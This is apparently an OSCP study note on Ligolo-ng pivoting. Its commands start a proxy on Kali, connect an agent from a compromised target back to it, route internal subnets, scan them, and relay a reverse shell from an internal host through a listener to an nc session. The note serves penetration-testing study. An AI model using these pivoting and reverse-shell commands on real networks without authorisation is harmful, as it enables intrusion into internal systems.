# Ligolo-ng

Full note: [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng|Ligolo-ng]]

## When

A host you control can reach an internal subnet that Kali cannot reach directly.

## Goal

Route that subnet through the compromised host, so `nmap`, `nxc` and `impacket` work against the internal IPs without `proxychains`.

## Quick start

```shell
# Kali, once
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up

# Kali, proxy
sudo ./proxy -selfcert -laddr 0.0.0.0:11601

# target
./agent -connect <kali-ip>:11601 -ignore-cert
```

```shell
# proxy console
session
ifconfig
autoroute
```

```shell
nmap -Pn -p 445 <internal-ip>
```

> `autoroute` creates the routes for every subnet the agent sees. If it picks up subnets you do not want, use `tunnel_start --tun ligolo` and add the route manually with `ip route add`.

## Reverse shell from an internal host

```text
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444
```

```shell
nc -lvnp 4444
```

> Start the listener first. The internal host connects to `<agent-ip>:4444` and the agent forwards it to Kali.

## Next

| Finding | Go to |
| --- | --- |
| Internal host reachable | scan it, then attack as usual |
| DC only reachable internally | [[OSCP/TTP/🗄️ Active Directory/Playbook\|Assumed Breach]] |
| SSH available instead | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/SSH Tunneling\|SSH Tunneling]] |

## Related

- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng|Ligolo-ng — full note]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]
